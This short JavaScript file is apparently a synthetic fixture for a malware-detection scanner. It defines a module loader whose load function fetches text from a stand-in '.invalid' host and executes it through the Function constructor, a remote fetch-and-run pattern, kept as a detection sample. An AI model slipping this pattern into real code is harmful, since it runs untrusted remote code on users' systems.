// FIXTURE ONLY - synthetic detection test sample, not real malware.
// The response text is kept in `s` and handed to the Function constructor in the same function.
// The host is .invalid; the scanner runs nothing.
var modules = {};

modules.loader = function (exports) {
  exports.load = async function (name) {
    var o = await fetch("https://stage.fixture.invalid/modules/" + name);
    var s = await o.text();
    return Function("exports", s)({});
  };
};
